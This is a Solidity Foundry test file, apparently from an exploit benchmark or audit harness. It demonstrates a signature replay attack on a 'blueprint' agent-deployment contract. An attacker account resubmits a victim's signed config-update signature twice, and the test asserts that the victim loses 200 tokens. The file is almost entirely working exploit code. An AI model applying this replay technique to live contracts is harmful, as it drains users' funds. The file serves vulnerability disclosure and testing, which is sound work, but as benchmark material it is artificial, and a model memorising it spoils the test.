// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_439_L06_r1 is ExhibitHarness {
    uint256 constant BOB_PK = 0xB0B;
    uint256 constant CAROL_PK = 0xCA401;
    address bob;
    address carol;
    bytes32 proj;
    bytes32 reqID;
    string constant UPDATED = "updatedConfig";
    string constant SERVER = "app.crestal.network";

    function exploit() internal override {
        bob = vm.addr(BOB_PK);
        carol = vm.addr(CAROL_PK);

        _victim(bob);
        _attacker(carol);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setupPayment();
        _setupBob();

        bytes memory sig = _signUpdate();
        uint256 balBefore = mockToken.balanceOf(bob);
        _attack(sig);
        uint256 balAfter = mockToken.balanceOf(bob);

        assertEq(balBefore - balAfter, 200e18, "replay did not drain victim");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _setupBob() private {
        proj = keccak256("proj-replay");
        mockToken.mint(bob, 1000e18);
        vm.prank(bob);
        mockToken.approve(address(blueprint), type(uint256).max);
        vm.prank(bob);
        reqID = blueprint.createAgentWithToken(
            proj, "proposal", workerAddress, "url", address(mockToken)
        );
    }

    function _signUpdate() private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(proj, UPDATED, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(BOB_PK, digest);
        return abi.encodePacked(r, s, v);
    }

    function _attack(bytes memory sig) private {
        vm.startPrank(carol);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), proj, reqID, UPDATED, sig
        );
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), proj, reqID, UPDATED, sig
        );
        vm.stopPrank();
    }
}
